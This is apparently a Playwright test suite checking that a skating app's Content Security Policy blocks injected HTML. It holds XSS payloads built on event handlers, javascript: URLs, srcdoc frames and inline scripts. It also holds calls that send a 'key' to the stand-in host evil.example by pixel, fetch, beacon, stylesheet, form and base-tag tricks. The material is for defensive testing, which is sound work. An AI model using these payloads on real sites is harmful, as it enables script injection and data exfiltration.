// v3.52: the lock (the Content Security Policy in index.html). Escaping is the first line; this is the second: even when
// something gets written into the page as HTML, it must not run, must not send anything anywhere, and must not point the
// page somewhere else. Every way in is tried twice: on the page as it is, and on the same page with the policy taken out,
// where each one has to work (or the test would prove nothing).
const { test, expect, prepare } = require('./fixtures');

const EVIL = 'https://evil.example';
/** HTML that runs code by itself when it is put into a page. Each writes its own name into window.__ran. */
const RUNS = {
    'image error handler': `<img src="data:,x" onerror="(window.__ran ||= []).push('image error handler')">`,
    'svg load handler': `<svg><svg onload="(window.__ran ||= []).push('svg load handler')"></svg></svg>`,
    'details toggle handler': `<details open ontoggle="(window.__ran ||= []).push('details toggle handler')"><summary>x</summary>y</details>`,
    'script inside a srcdoc frame': `<iframe srcdoc="<script>(parent.__ran ||= []).push('script inside a srcdoc frame')</script>"></iframe>`,
    'javascript: frame': `<iframe src="javascript:void((parent.__ran ||= []).push('javascript: frame'))"></iframe>`,
    'javascript: link': `<a class="lock-click" href="javascript:void((window.__ran ||= []).push('javascript: link'))">win a free skate</a>`,
    'button click handler': `<button class="lock-click" onclick="(window.__ran ||= []).push('button click handler')">ok</button>`
};

test.describe('the lock', () => {
    test.beforeEach(({}, info) => { test.skip(info.project.name !== 'desktop-light', 'runs once'); });

    /** Open the app; with { lock: false } the policy is taken out of the page on its way in. */
    async function open(page, context, { lock }) {
        const app = await prepare(page, context);
        const hits = [];
        await context.route(EVIL + '/**', (route) => { hits.push(route.request().url()); return route.fulfill({ status: 200, headers: { 'access-control-allow-origin': '*' }, body: 'ok' }); });
        if (!lock) await page.route(/\/skate\/(\?.*)?$/, async (route) => {
            const r = await route.fetch(), html = await r.text();
            const out = html.replace(/<meta http-equiv="Content-Security-Policy"[^>]*>/, '');
            expect(out).not.toBe(html);
            return route.fulfill({ response: r, body: out });
        });
        await app.open();
        await page.evaluate(() => { window.__refused = []; document.addEventListener('securitypolicyviolation', (e) => window.__refused.push(e.effectiveDirective)); });
        return { app, hits };
    }
    /** Write every piece of HTML into the page, click what wants a click, and say which of them ran. */
    const fire = (page) => page.evaluate(async (all) => {
        const box = document.createElement('div');
        document.body.appendChild(box);
        for (const html of all) { const d = document.createElement('div'); d.innerHTML = html; box.appendChild(d); }
        await new Promise(r => setTimeout(r, 400));
        box.querySelectorAll('.lock-click').forEach(n => n.click());
        // and code made from text, or written straight into a script tag, by something already inside
        await new Promise(r => setTimeout(() => {
            try { new Function('(window.__ran ||= []).push("code from text")')(); } catch { }
            const s = document.createElement('script'); s.textContent = '(window.__ran ||= []).push("inline script")'; document.head.appendChild(s);
            r();
        }, 0));
        await new Promise(r => setTimeout(r, 400));
        return [...new Set(window.__ran || [])].sort();
    }, Object.values(RUNS));
    const EVERY = [...Object.keys(RUNS), 'code from text', 'inline script'].sort();

    test('nothing written into the page runs (the same things all run when the lock is taken out)', async ({ page, context, browser }) => {
        await open(page, context, { lock: true });
        expect(await fire(page)).toEqual([]);
        expect(await page.evaluate(() => window.__refused.length)).toBeGreaterThanOrEqual(5);   // (engines count them differently)
        const bare = await browser.newContext({ serviceWorkers: 'block' });
        const p2 = await bare.newPage();
        await open(p2, bare, { lock: false });
        expect(await fire(p2)).toEqual(EVERY);
        await bare.close();
    });

    test('nothing in the page can reach an address that is not on the list, send a form away or move the page\'s base (all of it works when the lock is taken out)', async ({ page, context, browser }) => {
        const leak = (p) => p.evaluate(async (evil) => {
            const box = document.createElement('div');
            document.body.appendChild(box);
            box.innerHTML = `<img src="${evil}/pixel?key=1"><style>@import url(${evil}/sheet.css);</style><link rel="stylesheet" href="${evil}/link.css"><base href="${evil}/base/">`;
            await fetch(`${evil}/fetch?key=1`).catch(() => {});
            try { navigator.sendBeacon(`${evil}/beacon`, 'key'); } catch { }
            const f = document.createElement('iframe'); f.name = 'lockframe'; document.body.appendChild(f);
            box.insertAdjacentHTML('beforeend', `<form action="${evil}/form" method="get" target="lockframe"><input name="key" value="1"></form>`);
            const at = document.baseURI;
            box.querySelector('base')?.remove();
            try { box.querySelector('form').submit(); } catch { }      // (Firefox throws where the others stay quiet)
            await new Promise(r => setTimeout(r, 700));
            return { base: new URL(at).origin };
        }, EVIL);
        const path = (u) => new URL(u).pathname.slice(1);
        const a = await open(page, context, { lock: true });
        expect(await leak(page)).toEqual({ base: new URL(page.url()).origin });
        expect(a.hits.map(path)).toEqual([]);
        const bare = await browser.newContext({ serviceWorkers: 'block' });
        const p2 = await bare.newPage();
        const b = await open(p2, bare, { lock: false });
        expect(await leak(p2)).toEqual({ base: EVIL });
        expect([...new Set(b.hits.map(path))].sort()).toEqual(['beacon', 'fetch', 'form', 'link.css', 'pixel', 'sheet.css']);
        await bare.close();
    });

    test('what the app needs still works under it: the proof-of-work worker runs (and when it cannot start, the work is done anyway), a photo made here shows, the map has its tiles', async ({ page, context }) => {
        const tiles = [];
        const app = await prepare(page, context, { settings: { showChats: true } });
        await context.route('https://tile.openstreetmap.org/**', (route) => { tiles.push(route.request().url()); return route.abort(); });
        await app.open();
        await page.waitForFunction(() => window.SkateMod && window.SkateChat && SkateChat.booted, null, { timeout: 25000 });
        const worker = page.workers().length ? null : page.waitForEvent('worker', { timeout: 10000 });
        const mined = await page.evaluate(async () => {
            const sk = NostrTools.generateSecretKey(), t = { kind: 1, created_at: 1700000000, tags: [], content: 'x', pubkey: NostrTools.getPublicKey(sk) };
            const e = await SkateMod.mine(t, 8);
            return { at: e.created_at, bits: SkateMod.eventPow({ ...e, id: NostrTools.getEventHash(e) }) };
        });
        expect(mined.at).toBe(1700000000);
        expect(mined.bits).toBeGreaterThanOrEqual(8);
        if (worker) expect((await worker).url()).toContain('projects/js/chat-miner.js');   // v4.0: the app's own address for the chat core's miner (chat/core/pow-worker.js)
        // a picture the app makes on the device
        expect(await page.evaluate(() => new Promise((res) => {
            const c = document.createElement('canvas'); c.width = c.height = 4;
            c.toBlob((b) => { const i = new Image(); i.onload = () => res(i.naturalWidth); i.onerror = () => res(0); i.src = URL.createObjectURL(b); });
        }))).toBe(4);
        await app.view('programs');
        await page.click('#btn-rinks');
        await expect.poll(() => tiles.length, { timeout: 15000 }).toBeGreaterThan(0);
        await app.noErrors();
    });

    // v4.0: the miner is two files: the app's own address for it (chat-miner.js) and the chat core's miner, which that
    // one loads (chat/core/pow-worker.js). Either can be lost on the way.
    for (const [lost, what] of [['chat-miner.js', 'its own file is lost'], ['pow-worker.js', 'the file it loads is lost']]) {
        test(`a message still goes out when the proof-of-work worker cannot start (${what})`, async ({ page, context }) => {
            const app = await prepare(page, context, { settings: { showChats: true } });
            let refused = 0;
            await context.route(`**/${lost}*`, (route) => { refused++; return route.abort(); });
            await app.open();
            await page.waitForFunction(() => window.SkateMod && window.NostrTools, null, { timeout: 25000 });
            const mined = await page.evaluate(async () => {
                const t = (n) => ({ kind: 1, created_at: 1700000000 + n, tags: [], content: 'x' + n, pubkey: '0'.repeat(64) });
                const all = await Promise.race([Promise.all([SkateMod.mine(t(1), 8), SkateMod.mine(t(2), 8)]), new Promise(r => setTimeout(() => r(null), 8000))]);
                const later = all && await SkateMod.mine(t(3), 8);
                return all && [...all, later].map(e => [e.created_at - 1700000000, SkateMod.eventPow(e) >= 8]);
            });
            expect(mined).toEqual([[1, true], [2, true], [3, true]]);
            expect(refused).toBe(1);                                    // (asked for once, and not again: the work is done on the page from then on)
        });
    }

    test('a message does not wait behind a long piece of work (listing a public group, publishing a guide)', async ({ page, context }) => {
        const app = await prepare(page, context, { settings: { showChats: true } });
        await app.open();
        await page.waitForFunction(() => window.SkateMod && window.NostrTools, null, { timeout: 25000 });
        const first = await page.evaluate(async () => {
            const t = (n) => ({ kind: 1, created_at: 1700000000 + n, tags: [], content: 'x' + n, pubkey: '0'.repeat(64) });
            const long = SkateMod.mine(t(1), 40).then(() => 'the long one');   // (40 bits: it never ends)
            return Promise.race([SkateMod.mine(t(2), SkateMod.POW.chat).then((e) => (SkateMod.eventPow(e) >= SkateMod.POW.chat ? 'the message' : 'too little work')), long, new Promise(r => setTimeout(() => r('nothing'), 6000))]);
        });
        expect(first).toBe('the message');
    });
});
